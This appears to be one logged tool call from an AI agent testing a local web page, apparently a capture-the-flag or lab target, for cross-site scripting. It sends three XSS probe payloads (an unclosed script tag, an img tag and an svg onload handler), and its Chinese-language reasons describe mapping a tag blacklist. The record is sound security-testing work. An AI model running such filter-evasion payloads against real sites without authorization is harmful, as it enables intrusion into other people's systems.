# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"probe_unclosed_script","params":{"method":"GET","query":{"name":"\u003cscript\u003ealert('XSS')"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：无闭合的 script 标签，判定是否 script 关键字黑名单","tool_name":"do_http_request"},{"identifier":"probe_img_tag","params":{"method":"GET","query":{"name":"\u003cimg src=x\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：无斜杠的 img 标签，判定 img 是否被过滤","tool_name":"do_http_request"},{"identifier":"probe_svg_onload","params":{"method":"GET","query":{"name":"\u003csvg onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：svg onload 矢量，判定可用标签集合","tool_name":"do_http_request"}],"identifier":"probe_tag_blacklist"}
```

